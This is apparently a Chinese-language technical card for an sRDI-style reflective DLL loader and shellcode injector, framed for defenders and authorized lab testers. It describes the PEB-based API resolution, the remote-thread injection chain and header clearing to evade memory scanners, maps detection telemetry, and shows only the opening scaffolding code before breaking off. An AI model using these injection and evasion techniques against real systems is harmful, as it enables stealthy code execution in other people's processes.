# sRDI 风格反射 DLL 加载器（R-C2X-187）

语言/运行时：C++17（MSVC x64 单文件；另说明 sRDI 生成侧 Python 3.10+ 用法） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x 工具集）；生成侧参考 sRDI 提交 `9fdd5c44383039519accd1e6bac4acd5a046a92c`（组合许可，见文末）与 Python 3.10+ ｜ 前提与权限：仅已授权隔离靶场与自备无害 x64 `<DLL_PATH>`、`<SHELLCODE_FILE>`；转换与本地加载为普通用户权限；注入需目标 `<TARGET_PID>` 与 shellcode 同架构（x64）、非 PPL/受保护进程，调用方拥有 `PROCESS_CREATE_THREAD`、`PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE` 权限 ｜ 动作：`convert 校验 PE64 头与导出目录（RVA→文件偏移）→ 按节拼接映射镜像、收集 IMAGE_REL_BASED_DIR64 重定位与导入/TLS → 写出转换块；load 经 PEB→Ldr 解析 kernel32 导出 → VirtualAlloc 复制、应用重定位、解析导入、调用 TLS 与 DllMain；inject OpenProcess → VirtualAllocEx(RW) → WriteProcessMemory → VirtualProtectEx(RX) → CreateRemoteThread → WaitForSingleObject` ｜ 占位符：`<DLL_PATH>`、`<SHELLCODE_FILE>`、`<TARGET_PID>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应 R-C2X-187，给出一份可拼成单文件 `sRDI风格反射DLL加载器.cpp` 的 C++17 教学实现，面向防守方与授权测试人员说明 **sRDI 风格反射 DLL 加载**在隔离靶场中的组成、运行条件、注入步骤与检测观测：把自备 x64 DLL 的头部与各节原始数据拼成连续映射镜像，收集 `IMAGE_REL_BASED_DIR64` 重定位、导入表与 TLS 回调，写成可审阅的转换块 `<SHELLCODE_FILE>`（`convert`）；在本进程用 `PEB → Ldr → InMemoryOrderModuleList` 找到 `kernel32.dll` 并解析导出表，再按「分配 → 复制 → 重定位 → 导入 → TLS → 分节保护 → `DllMain`」反射加载（`load`）；或把上游 sRDI `Python/GenerateShellcode.py` 产出的位置无关 shellcode 写入同架构目标进程并以远程线程调用（`inject`）。

本卡不附带真实恶意 DLL、shellcode、凭据、公钥域名与外部地址。`<DLL_PATH>` 必须是自备的无害 x64 测试 DLL（`DllMain` 只返回 `TRUE`，可导出一个 `int __cdecl LabPing(void)` 返回固定值的函数），`<SHELLCODE_FILE>` 在 `convert` 模式是自产转换块、在 `inject` 模式必须是位置无关的 sRDI shellcode（转换块带 `SRDI` 魔数，`inject` 会拒绝并提示）。`load` 与 `inject` 必须显式传 `--lab-ack` 确认隔离靶场授权；不操作系统 DLL、不针对第三方软件、不写注册表、不设持久化、不访问网络。程序仅按 `kernel32.dll` 与自备 DLL 导入表加载依赖，不读取真实 C2 地址。

配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02），卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」，注释与文风按 [写作规范](../../../../../项目文档/写作规范.md)。机制依据库内 [sRDI：反射加载的 Shellcode 化——拆解注释](../../../../检测响应/内存与执行环境/进程注入家族/拆解注释/sRDI-反射加载Shellcode转换.md)、[进程注入家族机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程注入家族检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 [反射式DLL加载（R-C2X-28）](../../../../检测响应/免杀与终端规避/代码卡/注入/反射式DLL加载.md)；本卡只做**静态撰写与文档核对**，未编译、未运行、未采集 Sysmon/ETW 事件，证据状态为 `文档核对`。

### 调用链关键约定与易错点

1. **RVA 与文件偏移不是同一坐标**。`LoadLibrary(<DLL_PATH>)` 后模块基址加 RVA 可直接寻址，是因为加载器已按节映射映像；而磁盘或 `ReadFile` 读出的 RAW 字节里，RVA 必须换算为文件偏移：`offset = rva - Section.VirtualAddress + Section.PointerToRawData`（仅对落在节内的 RVA 成立；`rva < SizeOfHeaders` 的头部 RVA 与文件偏移相同）。解析导出目录时，`DataDirectory[0].VirtualAddress`、`IMAGE_EXPORT_DIRECTORY` 的 `Name`/`AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions` 都是 RVA，必须逐个换算并检查落在文件范围内；否则会读到错位名字，表现为“导出找不到”或崩溃。清单中的「解析导出目录（或取导出 `ReflectiveLoader`）」在本卡对应 `resolveExport`：优先按 `--export` 指定名字查找，未指定时先试 `ReflectiveLoader`，再回退第一个具名导出；命中名字后取 `AddressOfNameOrdinals[i]` 作为下标索引 `AddressOfFunctions`，而不是用 `i` 直接索引。导出目录内 RVA 指向的是转发字符串（`MODULE.Func`）而非代码，本卡在转换侧拒绝把转发导出当入口。
2. **sRDI Python 生成侧与选项对应关系**。上游脚本 `Python/GenerateShellcode.py` 的典型调用为 `python GenerateShellcode.py -i <DLL_PATH> -f 2 -p 1 -o <SHELLCODE_FILE>`：`-i <REF_DLL>` 输入自备 DLL（D02 占位符落名 `<DLL_PATH>`）；`-f <FORMAT>` 选择输出格式，`-f 2` 输出 DLL / 位置无关 shellcode；`-p <FLAGS>` 是处理位掩码，`-p 1` 对应 `SRDI_CLEARHEADER`（不保留完整 DOS 头、只保留 `e_lfanew` 槽与 NT 头起内容，见上游 `ShellcodeRDI.c` 的 `SRDI_CLEARHEADER 0x1`、`SRDI_CLEARMEMORY 0x2`、`SRDI_OBFUSCATEIMPORTS 0x4`、`SRDI_PASS_SHELLCODE_BASE 0x8`）。上游流程是「编译好的位置无关引导器 + 原始 DLL 字节」拼接：引导器用 `call +0; pop` 自定位，把 DLL 指针、导出名哈希、用户数据与 flags 交给内嵌 `LoadDLL`。本卡 `convert` 模式复现其中的转换核心（校验、拼镜像、清头、序列化重定位/导入），`load` 模式用 C++ 等价实现 STUB 的 PEB 解析、分配、重定位、导入、TLS 与 `DllMain`；`inject` 模式消费上游生成的位置无关 shellcode。`<SHELLCODE_BIN>` 在 D02 统一为 `<SHELLCODE_FILE>`。
3. **转换核心：连续镜像与清头**。按 `SizeOfImage` 分配零填充缓冲区，先复制前 `SizeOfHeaders` 字节，再把每个节的 `SizeOfRawData` 字节从 `PointerToRawData` 复制到 `VirtualAddress`；`SizeOfRawData == 0` 的 `.bss` 类节保持清零。清头模式把 `[0, e_lfanew)` 全部清零、只把 `e_lfanew` 写回偏移 `0x3C` 的槽位，这样内存里没有 `MZ`，但按 `e_lfanew` 取 NT 头仍成立。重定位由「收集」与「应用」两步组成：`convert` 只遍历 `IMAGE_DIRECTORY_ENTRY_BASERELOC` 块，跳过 `IMAGE_REL_BASED_ABSOLUTE`（0，对齐填充），收下每条 `IMAGE_REL_BASED_DIR64`（10）的 8 字节槽 RVA，其他类型（`HIGHLOW`、`HIGH`、`LOW` 等）直接按 `E_VERIFY` 拒绝；`load` 在实际落点 `delta = 新基址 - ImageBase` 非零时按槽位把 64 位值加 `delta`。转换块布局固定为「`BlobHeader` + 镜像 + `BlobReloc[]` + `BlobImport[]` + TLS 回调 RVA[] + 字符串池」，头内所有偏移均为相对块起点的字节偏移，写入前逐个核对不越过 16 MiB 上限。
4. **反射加载存根的 PEB 解析（`GS:[0x60]`）**。上游存根与清单中的解析链为：x64 下 `gs:[0x60]` 读 `PEB` → `PEB.Ldr` → `PEB_LDR_DATA.InMemoryOrderModuleList`（链表节点是 `LDR_DATA_TABLE_ENTRY.InMemoryOrderLinks`，位于条目偏移 `0x10`，用 `CONTAINING_RECORD` 回推）→ 逐项比较 `BaseDllName` 找 `kernel32.dll` → 读其导出目录 → 解析 `LoadLibraryA`、`GetProcAddress`、`VirtualAlloc`、`VirtualProtect`、`FlushInstructionCache`。本卡 `load` 模式在 C++ 中实现同一链条，走 PEB 而非静态 `GetProcAddress`；`kernel32.dll` 的导出多为转发项（如 `KERNELBASE.LoadLibraryA`），`resolveExportInModule` 会识别落在导出目录区间内的 RVA、解析 `MODULE.Func` 并在 PEB 中找目标模块后递归（深度上限 8），找不到则失败。存根在实际注入进程里运行，同样不需要 `LoadLibrary`；它按 x64 调用约定从 shellcode 起点自定位，最终调用 `DllMain(hModule, DLL_PROCESS_ATTACH, ...)`。注意 sRDI 向 `lpvReserved` 传 `(LPVOID)1` 表示“手工映射”，本卡 `load` 传 `nullptr`（对齐 Windows 动态加载约定），若自备 DLL 检查 `lpvReserved` 需自行对齐。
5. **`load` 顺序与失败回滚**。顺序必须是「分配 RW → 复制镜像 → 重定位 → 导入 → TLS 回调 → 分节改保护 + `FlushInstructionCache` → `DllMain(DLL_PROCESS_ATTACH)`」，重定位与 IAT 补丁都写入已复制节数据，先做再复制会被覆盖。导入优先用 `OriginalFirstThunk`，为 0 回退 `FirstThunk`；序号导入用 `IMAGE_SNAP_BY_ORDINAL64` 判定并传 `MAKEINTRESOURCEA(ordinal)`。依赖模块经 PEB 解析出的 `LoadLibraryA` 加载、函数用 `GetProcAddress` 解析，全部句柄记录并在清理时逆序 `FreeLibrary`。`DllMain` 返回 `FALSE` 时按加载器语义不再调用 `DLL_PROCESS_DETACH`，直接释放；返回 `TRUE` 时清理阶段才调用 DETACH，然后 `VirtualFree`。`--call-export <name>` 仅用于自备测试 DLL 的零参数导出（如 `int __cdecl LabPing(void)`），签名不符会破坏调用栈，属靶场专有选项。
6. **注入侧的权限、位数与释放时机**。`inject` 按清单只申请 `PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE`；`OpenProcess` 返回 `ERROR_ACCESS_DENIED` 归 `E_PERM`（受保护/PPL 进程、权限不足的常见结果），`ERROR_INVALID_PARAMETER` 归 `E_NOT_FOUND`（PID 不存在）。`IsWow64Process` 为 `TRUE` 表示目标是 32 位（WOW64）进程，x64 shellcode 必须拒绝；PPL 进程无法 `OpenProcess`，属预期失败而非重试对象。远程页先 `PAGE_READWRITE` 写入，再用 `VirtualProtectEx` 转 `PAGE_EXECUTE_READ`（RX，避免常驻 RWX），然后 `CreateRemoteThread` 入口指向远程页起始、`WaitForSingleObject` 等待；**只有线程退出后**才 `VirtualFreeEx(MEM_RELEASE)`，超时或等待失败时不释放远程页、不调用 `TerminateThread`，避免撤销仍在执行的代码。
7. **失败分支与易错点汇总**。① DLL 含 TLS 回调：sRDI 存根与本卡 `load` 都支持，转换时收集回调 RVA 并在重定位后、改保护与 `DllMain` 前按 `DLL_PROCESS_ATTACH` 逐个调用；简化存根若不含 TLS 支持会漏调，DLL 依赖 TLS 初始化时表现异常。② 延迟导入（`DataDirectory[13]`）：本卡 `convert` 记录标志并记 WARN，`load` 以 `E_VERIFY` 拒绝，需先去掉 `/DELAYLOAD` 重编 DLL 或在存根中补解析；清单所说“需存根支持”即指此。③ 清除头部后 `hooks`/工具依赖的 `MZ` 检索失败：内存扫描器、加载器及部分 DLL 自身逻辑按 `MZ` 定位映像会失败；本卡在 `convert --clear-header` 时记 `pe.header_cleared` 警告，可按不清头重转。④ 位数不符：x64 加载器拒绝 `Machine != AMD64`，`inject` 拒绝 WOW64 目标。⑤ 导出找不到或为转发项：分别返回 `E_NOT_FOUND`（1）与 `E_VERIFY`（3）；`--export ReflectiveLoader` 在自备 DLL 无该导出时失败，属预期。⑥ 远程线程退出码非 0 不改变加载器退出码，只写入 `thread.exited` 日志。
8. **检测观测方向**。反射加载不经过 `LdrLoadDll`，目标进程的 PEB 模块列表中**没有该 DLL**，内核映像加载通知不触发，因此 Sysmon 7（`ImageLoad`）中缺失对应 `<DLL_PATH>` 加载记录；但注入动作产生 Sysmon 8（`CreateRemoteThread`）、Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `0x1FFFFF` 一类组合时含 `0x20`/`0x8`）、`VirtualAllocEx`/`VirtualProtectEx`/`WriteProcessMemory` 的 ETW 与内存页 RW→RX 翻转；内存中可见无 `MZ` 头或头被清零的 PE 节、私有可执行页，线程起始地址落在该私有页；`load` 模式本进程内可见 `DllMain` 执行但没有模块加载记录与预取文件映射。对应 Sysmon/ETW 字段与误报条件见收尾「对应检测观测」。

## 配置、占位符与日志

本卡只使用 D02 第 2 节已登记的占位符；清单中的 `<REF_DLL>` 对应 `<DLL_PATH>`，`<SHELLCODE_BIN>` 对应 `<SHELLCODE_FILE>`，不新增占位符：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<DLL_PATH>` | path；本卡默认 `./lab/demo.dll`；≤260 字符，无 `..` 段，RAW 文件 ≤64 MiB | `dll_path` | `CSKF_DLL_PATH` | `CSKF_DLL_PATH_DEFAULT` | `--dll` | `convert` 输入与 `selftest` 可选试转的自备 x64 DLL |
| `<SHELLCODE_FILE>` | path；默认 `./payload/srdi.bin`；1 B–16 MiB | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | `convert` 输出转换块；`load` 读转换块；`inject` 读位置无关 sRDI shellcode |
| `<TARGET_PID>` | uint32；默认 `1234`；正整数，拒绝 0 与系统 PID 4 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | `inject` 的目标进程 PID；须为同架构自有靶进程 |
| `<CONFIG_FILE>` | path；默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum；默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值 |

本卡自有命令行选项（不占用 D02 占位符）：位置参数 `convert`、`load`、`inject`、`selftest` 四选一；`--export <name>`（`convert` 选定导出名，缺省先试 `ReflectiveLoader` 再取首个具名导出）；`--clear-header`（`convert` 清 DOS 头，对应 `-p 1`/`SRDI_CLEARHEADER`）；`--call-export <name>`（`load` 在 `DllMain` 后调用零参数导出，仅自备测试 DLL）；`--timeout-ms <ms>`（`inject` 等待，1–300000，默认 10000）；`--lab-ack`（`load`/`inject` 必填的靶场确认）；`--help`。合并顺序为「命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏」。默认配置不存在跳过并记 WARN；显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`）。JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容退出 3（`E_JSON`）；已知字段类型不符（如 `target_pid` 为字符串）退出 3（`E_VERIFY`）；最终级别非枚举、路径非法、PID 为 0/4 退出 1（`E_ARG`）。未知字段忽略并各记一条 `config.unknown_field` WARN（只记字段名）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json` 校验）：

```json
{
  "dll_path": "./lab/demo.dll",
  "shellcode_file": "./payload/srdi.bin",
  "target_pid": 1234,
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`./lab/demo.dll` 为自备无害测试 DLL，`./payload/srdi.bin` 为自产转换块或上游生成的位置无关测试 shellcode；不含真实令牌、凭据与主机信息，用完删除，不提交入库。
检测/噪声：读取配置只产生本地文件打开/读取行为，不分配可执行内存、不注入；`config.loaded` 只记日志级别、模式与是否加载了 JSON，不打印配置全文与路径值。

`stderr` 日志按 D02 第 4 节输出 UTF-8 无 BOM 的 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `srdiloader`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节并转义），可选 `err`、`bytes`、`duration_ms`（不适用时省略）。事件名：`config.default_missing`、`config.unknown_field`、`config.loaded`、`convert.begin`、`pe.verified`、`pe.delay_import`、`pe.tls`、`pe.header_cleared`、`convert.ok`、`load.begin`、`mem.allocated`、`reloc.applied`、`import.resolved`、`tls.called`、`protect.applied`、`dllmain.attach`、`export.called`、`cleanup.done`、`process.opened`、`mem.written`、`mem.protected`、`thread.created`、`thread.exited`、`inject.ok`、`selftest.begin`、`selftest.convert`、`selftest.ok`、`fatal`。日志不打印 shellcode/DLL 字节、导入函数真实地址或绝对内存地址，只记计数、长度、阶段与退出码。

虚构的成功流程日志示例（时间戳与计数为示意值，非实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"srdiloader","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO mode=inject"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"srdiloader","event":"process.opened","session_id":"","task_id":"","rc":0,"msg":"target opened for injection: pid=1234"}
{"ts":"2026-12-23T08:00:00.140Z","level":"INFO","component":"srdiloader","event":"mem.protected","session_id":"","task_id":"","rc":0,"msg":"remote page changed RW->RX"}
{"ts":"2026-12-23T08:00:00.145Z","level":"INFO","component":"srdiloader","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread started at shellcode base"}
{"ts":"2026-12-23T08:00:01.210Z","level":"INFO","component":"srdiloader","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited; exit_code=4096"}
{"ts":"2026-12-23T08:00:01.211Z","level":"INFO","component":"srdiloader","event":"inject.ok","session_id":"","task_id":"","rc":0,"msg":"injection completed and remote page released","bytes":18432,"duration_ms":1081}
```
条件：仅在已授权隔离靶场运行；`stderr` 可由调用方重定向到仅当前用户可读写的临时文件（如 `2> run.jsonl`），用 `jq -c . run.jsonl` 校验每行合法性，用完删除且不提交。
检测/噪声：日志为本程序自产记录，不是 EDR/ETW/Sysmon 遥测；`msg` 只含阶段、计数、PID 与线程退出码（sRDI shellcode 常返回模块基址或结果值），不含字节与地址。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`selftest` 通过；`convert` 成功写出转换块；`load` 完成重定位/导入/TLS/DllMain/清理；`inject` 线程在超时前退出并释放远程页 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值、模式非法、超时/PID 越界；缺 `--lab-ack`；路径为空/超 260 字符/含 `..` 段；显式配置不存在；目标 PID 不存在；`load --call-export` 或 `convert --export` 找不到导出（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 配置或文件非权限类读写失败；`VirtualAlloc`/`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`CreateRemoteThread` 非权限类失败；`WaitForSingleObject` 超时（`E_TIMEOUT`）或失败；未预期 C++ 异常兜底 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法/编码/BOM/重复键/顶层非对象/超 1 MiB/尾随内容（`E_JSON`）；已知字段类型不符、`CSKF_TARGET_PID` 非 uint32；非 PE32+ AMD64、节/重定位/导入/TLS 越界或不支持的重定位类型、延迟导入、转换块魔数/版本/段范围错误、`inject` 输入是 PE 或本卡转换块、目标为 WOW64、`DllMain` 返回 FALSE（`E_VERIFY`） |
| 4 | `E_PERM` | 配置/DLL/shellcode 读取 `ERROR_ACCESS_DENIED`；`VirtualAlloc`/`VirtualAllocEx`/`VirtualProtectEx`/`WriteProcessMemory` 返回访问拒绝；`OpenProcess` 被拒（含受保护进程） |

构建：`cl /nologo /std:c++17 /EHsc /MT /O2 /W3 /utf-8 /D_CRT_SECURE_NO_WARNINGS sRDI风格反射DLL加载器.cpp kernel32.lib`（MSVC 19.3x 及以上、VS 2022 x64 Native Tools Command Prompt、Windows SDK 10.0.22621；输出 `sRDI风格反射DLL加载器.exe`，编译产物与测试 DLL/shellcode 均不提交）。

校验：`sRDI风格反射DLL加载器.exe selftest`（期望退出码 0，`stdout` 末行以 `selftest ok: peb_exports=1 rva_formula=1 convert_dry_run=` 开头；自检只解析 PEB 导出、核对 RVA→文件偏移公式，并在 `<DLL_PATH>` 存在时做一次不写盘的内存转换试跑，不分配可执行页、不建远程线程）。

## 代码单元

源码按职责分为 12 段，下方每段依次为解析、一个代码块（块首一句「`sRDI风格反射DLL加载器.cpp` 第 n/12 段」标注注释）与紧邻的 `条件：`、`检测/噪声：` 两行。各段按源码顺序拼合（去掉各块首行段标注注释可编译，保留亦可）即得 `sRDI风格反射DLL加载器.cpp`（UTF-8 无 BOM）。除 `main` 外全部符号在匿名命名空间内，不引用自定义头文件、不链接 `ntdll.lib`。

### 1. 文件头、编译期常量、转换块结构与受控错误

本段给出编译前提、头文件集合、上限常量、D02 默认宏、转换块三张固定布局结构与 `CardError` 受控错误类型；`BlobHeader` 以 `#pragma pack(1)` 固定 68 字节，写读两侧一致，字段偏移不经编译器对齐推断。

```cpp
// sRDI风格反射DLL加载器.cpp 第 1/12 段：文件头、编译期常量、转换块结构与受控错误
// R-C2X-187 sRDI 风格反射 DLL 加载器（转换 / 本进程反射加载 / 远程注入）
// 用途：convert 把自备 x64 DLL 转成描述表+映射镜像；load 在本进程按 PEB 解析 API 并反射加载；inject 注入位置无关 sRDI shellcode。
// 输入：--dll/CSKF_DLL_PATH、--shellcode/CSKF_SHELLCODE_FILE、--pid/CSKF_TARGET_PID、--config/CSKF_CONFIG；仅隔离靶场。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、MSVC 19.3x x64；不依赖自定义头文件与 ntdll.lib。
// 输出：stderr JSON Lines 日志（D02 第 4 节）、转换块文件与退出码 0–4（D02 第 5.1 节）。
#define _CRT_SECURE_NO_WARNINGS
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10 基线：IsWow64Process 等 API
#endif
#include <windows.h>
#include <winternl.h>        // UNICODE_STRING；不使用其中不完整的 LDR 结构定义
#include <intrin.h>          // __readgsqword：x64 下读 TEB/PEB
#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <cwctype>
#include <exception>
#include <string>
#include <vector>

namespace {
// 转换块魔数为小端字节 'S','R','D','I'；version 用于拒绝未知布局。
constexpr uint32_t kBlobMagic = 0x49445253u;
constexpr uint32_t kBlobVersion = 1;
// flags：bit0 = 已清除 DOS 头（MZ 清零，仅保留 e_lfanew 槽与 NT 头起内容）；bit1 = DLL 含延迟导入。
constexpr uint32_t kFlagHeaderCleared = 0x1u, kFlagDelayImport = 0x2u;
// 输入与结构上限：防损坏文件触发超大分配、无限循环或 32 位偏移溢出。
constexpr uint32_t kMaxDllBytes = 64u * 1024u * 1024u;
constexpr uint32_t kMaxShellcodeBytes = 16u * 1024u * 1024u;
constexpr uint32_t kMaxConfigBytes = 1048576u;
constexpr uint32_t kMaxSections = 96u, kMaxRelocs = 200000u, kMaxImports = 4096u;
constexpr uint32_t kMaxTlsCallbacks = 64u, kMaxStringLen = 512u, kMaxForwardDepth = 8u;
constexpr uint32_t kSectionAlign = 0x1000u;
// D02 第 2、6 节占位符默认宏；仅隔离靶场默认值，不得改成真实地址与凭据。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_DLL_PATH_DEFAULT
#define CSKF_DLL_PATH_DEFAULT "./lab/demo.dll"
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/srdi.bin"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234u
#endif
// 受控错误：code 为 D02 第 5.1 节退出码 0–4，shortCode 为第 5.2 节短码，detail 写入 fatal 日志 err。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
// 转换块头固定小端布局，位于 <SHELLCODE_FILE> 偏移 0；所有 offset 均为相对块起点的字节偏移。
#pragma pack(push, 1)
struct BlobHeader {
    uint64_t preferredBase;  // DLL OptionalHeader.ImageBase，load 据此计算重定位 delta
    uint32_t magic, version, flags;          // 魔数、版本、清头/延迟导入标志
    uint32_t imageSize, entryRva, headersSize; // 映射镜像大小、入口 RVA、头部复制长度
    uint32_t exportRva;                      // convert 选定导出函数的 RVA（0 表示未选）
    uint32_t relocCount, relocOffset;        // DIR64 槽位 RVA 数组
    uint32_t importCount, importOffset;      // 导入项数组
    uint32_t tlsCount, tlsOffset;            // TLS 回调 RVA 数组
    uint32_t stringsOffset, stringsSize;     // NUL 结尾 ANSI 名称池（导入 DLL/函数名）
};
struct BlobReloc { uint32_t rva; };          // IMAGE_REL_BASED_DIR64 的 8 字节槽 RVA
// iatRva 为写入解析结果的槽位 RVA；dllNameOff/funcNameOff 指向字符串池；ordinal 非 0 表示按序号导入。
struct BlobImport { uint32_t iatRva, dllNameOff, funcNameOff, ordinal; };
#pragma pack(pop)
// 固定布局自检：若编译器改变打包布局则编译失败，避免写读两侧错位。
static_assert(sizeof(BlobHeader) == 68 && sizeof(BlobReloc) == 4 && sizeof(BlobImport) == 16, "blob layout");
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；由 loadConfig 按 <LOG_LEVEL> 更新
```
条件：见卡头前提；本段另需 MSVC 19.3x x64 与 Windows SDK 10.0.22621 编译，仅用于隔离靶场自备 DLL 与自有测试进程。
检测/噪声：无独立行为，随主流程（配置合并、转换、加载或注入）触发；本段只有编译期常量与静态存储，不产生文件、进程或内存事件。

### 2. 日志输出、时间戳、JSON 转义与文件/错误辅助

本段实现 `stderr` JSON Lines 日志（级别映射、RFC 3339 UTC 毫秒时间戳、JSON 转义、可选 `err`/`bytes`/`duration_ms`），以及 UTF-8/UTF-16 转换、整文件读写、`winErr` 与 `alignUp` 辅助。读文件按失败原因分流：不存在 `E_NOT_FOUND`（1）、拒绝访问 `E_PERM`（4）、空文件或超限 `E_VERIFY`（3）、其他 I/O `E_INTERNAL`（2）。

```cpp
// sRDI风格反射DLL加载器.cpp 第 2/12 段：日志输出、时间戳、JSON 转义与文件/错误辅助
// levelOf：把级别名映射为 0..3 阈值；未知名称返回 -1，由 loadConfig 按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符，输出不含外层引号；UTF-8 多字节原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out.push_back('\\'); out.push_back(static_cast<char>(c)); }
        else if (c >= 0x20 && c != 0x7F) out.push_back(static_cast<char>(c));
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：返回带 Z 的 RFC 3339 UTC 毫秒时间戳，如 2026-12-23T08:00:00.123Z。
std::string utcNow() {
    SYSTEMTIME st; GetSystemTime(&st);
    char b[32];
    std::snprintf(b, sizeof(b), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ", st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return b;
}
// emitLog：按 g_logLevel 过滤并输出一行 D02 JSON Lines；err 非空才写 err，bytes/durationMs >= 0 才写可选字段。
void emitLog(const char* level, const char* event, int rc, const std::string& msg,
             const std::string& err = std::string(), long long bytes = -1, long long durationMs = -1) {
    int lvl = levelOf(level);
    if (lvl < 0 || lvl < g_logLevel) return;  // 低于阈值或非法级别名直接丢弃
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + level + "\",\"component\":\"srdiloader\",\"event\":\"" + event +
                       "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) + ",\"msg\":\"" + jsonEscape(msg) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err.substr(0, 240)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);  // stderr 无缓冲语义由调用方重定向文件
}
// winErr：格式化 Win32 错误码为短文本，写入日志 err 字段或异常 detail。
std::string winErr(DWORD e) { return "win32=" + std::to_string(static_cast<unsigned long>(e)); }
// toWide：把 UTF-8 窄字符串转 UTF-16；空串或转换失败返回空串，供 CreateFileW 等宽字符 API 使用。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return std::wstring();
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()), &w[0], n);
    return w;
}
// readWholeFile：读入整个文件并返回字节；不存在 E_NOT_FOUND(1)、拒绝访问 E_PERM(4)、空/超限 E_VERIFY(3)、其他 E_INTERNAL(2)。
std::vector<uint8_t> readWholeFile(const std::wstring& path, uint32_t maxBytes, const char* what) {
